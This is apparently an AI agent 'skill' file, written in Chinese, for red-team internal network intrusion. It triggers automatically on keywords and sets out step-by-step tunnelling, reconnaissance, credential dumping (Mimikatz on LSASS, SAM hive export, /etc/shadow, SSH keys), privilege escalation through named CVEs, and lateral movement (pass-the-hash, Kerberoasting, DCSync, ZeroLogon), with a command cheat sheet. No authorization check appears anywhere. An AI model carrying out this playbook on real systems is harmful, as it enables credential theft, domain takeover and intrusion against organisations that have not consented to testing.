---
name: red-team-internal
description: |
  当需要进行内网渗透、域渗透、横向移动、提权、凭据窃取、代理隧道、端口转发、PTH、PTT、Kerberoasting、BloodHound等任务时使用此技能。 触发词包括：内网渗透、域渗透、横向移动、提权、凭据窃取、代理隧道、端口转发、SOCKS、DNS隧道、PTH、PTT、Kerberoasting、BloodHound、域控、横向移动、票据传递。
agent_created: true
---

# red-team-internal · 内网渗透与提权 Skill

> 内网渗透与提权专项 Skill。覆盖代理隧道、域渗透、横向移动、提权、凭据窃取全流程。

---

## 一、触发场景

本 Skill 在以下场景自动触发：

1. 用户已获取初始立足点（WebShell / 反弹 Shell），要求进入内网
2. 用户提到域渗透、横向移动、提权、凭据窃取等关键词
3. 用户要求搭建代理隧道（SOCKS / HTTP 隧道 / DNS 隧道）
4. 用户提到 PTH、PTT、Kerberoasting、BloodHound 等内网技术

---

## 二、标准工作流（Phase 2 后半段）

按以下顺序执行，根据目标环境调整：

### Step 1：代理与隧道搭建（打通内网通道）

```
目标：建立稳定的内网代理通道

执行动作：
  - SOCKS 代理：
      (1) FRP（frpc + frps）
      (2) EarthWorm（ew）
      (3) Neo-reGeorg（HTTP 隧道）
  - 端口转发：
      (1) netsh（Windows）
      (2) iptables（Linux）
      (3) socat
  - HTTP 隧道（绕过防火墙）：
      (1) reGeorg
      (2) tun2socks
  - DNS 隧道（隐蔽通信）：
      (1) dnscat2
      (2) iodine

选择依据：
  - 目标出网限制 → HTTP 隧道 / DNS 隧道
  - 目标不出网 → 正向代理（目标主动连接攻击机）
  - 目标可出网 → 反向代理（攻击机连接目标）

输出归档：work-space/[目标]/findings/proxy-config.txt
```

### Step 2：主机信息收集（摸清内网拓扑）

```
目标：收集本机及域内信息，绘制内网拓扑

执行动作（Windows）：
  - 本机信息：
      systeminfo / whoami / net user / net localgroup
  - 网络信息：
      ipconfig /all / arp -a / route print / netstat -ano
  - 域信息：
      net view / nltest /dclist:domain / nslookup -type=SRV _ldap._tcp.domain
  - 进程与服务：
      tasklist /v / net start / wmic service list

执行动作（Linux）：
  - 本机信息：
      uname -a / id / w / last / cat /etc/passwd
  - 网络信息：
      ifconfig / ip addr / arp -a / route -n / netstat -ano
  - 进程与服务：
      ps aux / systemctl list-units

输出归档：work-space/[目标]/recon/host-info.txt
```

### Step 3：凭据窃取（获取更多账号）

```
目标：从内存、文件、配置中提取凭据

执行动作（Windows）：
  - LSASS 进程内存：
      (1) Mimikatz（sekurlsa::logonpasswords）
      (2) ProcDump + Mimikatz（离线提取）
  - SAM 数据库：
      (1) reg save hklm\sam sam.hiv
      (2) reg save hklm\security security.hiv
      (3) 离线破解（secretsdump.py）
  - 浏览器凭据：
      (1) LaZagne（browser 模块）
  - 应用凭据：
      (1) 配置文件（config.js / .env / web.config）
      (2) 数据库凭据（连接字符串）

执行动作（Linux）：
  - /etc/shadow（密码哈希）
  - /etc/passwd（用户列表）
  - ~/.ssh/（SSH 私钥）
  - 配置文件（/var/www/html/config.php）

输出归档：work-space/[目标]/findings/credentials.txt
```

### Step 4：提权（获取 SYSTEM / root 权限）

```
目标：从普通用户权限提升至 SYSTEM / root 权限

执行动作（Windows）：
  - 系统信息收集（寻找缺失补丁）：
      (1) Watson（.NET 程序）
      (2) Windows-Exploit-Suggester（Python）
  - 提权漏洞利用：
      (1) 内核漏洞（CVE-2020-1472 / CVE-2021-1732 等）
      (2) 服务权限配置错误（服务路径可写）
      (3) 注册表权限配置错误
      (4) 计划任务（计划任务可执行文件可写）
  - 令牌模拟（Token Impersonation）：
      (1) RoguePotato / PrinterBug
      (2) JuicyPotatoNG

执行动作（Linux）：
  - 系统信息收集：
      (1) LinPEAS（自动化提权脚本）
      (2) uname -a / cat /etc/issue
  - 提权漏洞利用：
      (1) 内核漏洞（CVE-2021-4034 / CVE-2022-0847 等）
      (2) SUID 程序（find / -perm -4000 2>/dev/null）
      (3) Sudo 权限配置错误（sudo -l）
      (4) Cron 任务（计划任务可执行文件可写）

输出归档：work-space/[目标]/findings/privilege-escalation.md
```

### Step 5：横向移动（控制更多主机）

```
目标：从当前主机横向移动至其他主机

执行动作（域环境）：
  - PTH（Pass the Hash）：
      (1) Impacket（psexec.py / smbexec.py）
      (2) CrackMapExec
  - PTT（Pass the Ticket）：
      (1) Mimikatz（kerberos::ptt）
      (2) Rubeus（ptt / ptt / ptt）
  - Kerberoasting（服务账号口令破解）：
      (1) GetUserSPNs.py（Impacket）
      (2) Rubeus（kerberoast）
  - ASREPRoasting（无 Kerberoasting 权限时）：
      (1) GetNPUsers.py（Impacket）
  - 域控渗透：
      (1) DCSync（Mimikatz / secretsdump.py）
      (2) ZeroLogon（CVE-2020-1472）
      (3) PetitPotam（NTLM 中继）

执行动作（工作组环境）：
  - 相同口令横向：
      (1) 使用已获取口令尝试其他主机
  - IPC$ 连接：
      (1) net use \\target\ipc$ /u:user pass

输出归档：work-space/[目标]/findings/lateral-movement.md
```

---

## 三、核心工具速查

详细工具列表见 `references/01_工具速查表.md`。

常用命令速查：

```bash
# 域信息查询（Linux / Windows）
nslookup -type=SRV _ldap._tcp.domain.com

# PTH（Impacket）
psexec.py domain/user:pass@target
psexec.py -hashes :ntlmhash domain/user@target

# Kerberoasting
GetUserSPNs.py -dc-ip dc-ip domain/user:pass -request

# BloodHound 数据收集
SharpHound.exe -c All
SharpHound.ps1 -CollectionMethod All

# 凭据提取（Mimikatz）
mimikatz.exe "sekurlsa::logonpasswords" "exit"
```

---

## 四、与其他 Skill 的协同

```
red-team-web
  ↓ 输出：初始立足点（WebShell / 反弹 Shell）
red-team-internal（本 Skill）
  ↓ 输出：域控权限、横向移动路径、更多凭据
red-team-post-exploitation
  ↓ 输出：权限维持方案、免杀 Payload
red-team-workflow
  ↓ 输出：完整报告、经验沉淀
```

---

## 五、参考资料

本 Skill 的详细技术细节存储在 `references/` 目录：

| 文件 | 内容 |
|------|------|
| `references/01_代理与隧道基础.md` | SOCKS/端口转发/HTTP 隧道/DNS 隧道 |
| `references/02_域渗透与横向移动基础.md` | PTH/PTT/Kerberoasting/BloodHound |
| `references/01_主机信息收集与提权基础.md` | Windows/Linux 信息收集/提权方法 |
| `references/02_凭据窃取基础.md` | LSASS/SAM/浏览器/应用凭据 |
| `references/01_工具速查表.md` | 内网渗透类工具清单 |

---

**版本**：v1.0
**最后更新**：2026-06-15
**状态**：✅ 已完成
